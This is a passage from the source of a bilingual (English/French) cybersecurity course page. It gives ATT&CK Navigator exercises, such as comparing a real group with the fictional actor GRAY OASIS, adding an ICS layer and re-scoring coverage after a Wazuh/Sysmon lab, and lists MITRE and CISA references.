    'Ouvrez la page ATT&CK d’un vrai groupe aux méthodes proches et comparez ses techniques avec GRAY OASIS grâce à une troisième couche (expression a + c). Ajoutez une couche pour le scénario IoT/OT de la partie 3 avec le domaine ATT&CK for ICS. Renotez la couche de couverture après le lab Mini SOC, une fois les règles Wazuh et Sysmon en place.') },
  { type: 'h3', text: b('References', 'Références') },
  { type: 'list', items: [
    b('MITRE ATT&CK Enterprise v20: https://attack.mitre.org', 'MITRE ATT&CK Enterprise v20 : https://attack.mitre.org'),
    b('ATT&CK Navigator user guide: https://github.com/mitre-attack/attack-navigator', 'Guide d’utilisation d’ATT&CK Navigator : https://github.com/mitre-attack/attack-navigator'),
    b('MITRE Center for Threat-Informed Defense: https://ctid.mitre.org', 'MITRE Center for Threat-Informed Defense : https://ctid.mitre.org'),
    b('CISA, “Best Practices for MITRE ATT&CK Mapping” (2023)', 'CISA, « Best Practices for MITRE ATT&CK Mapping » (2023)'),
  ] },
];
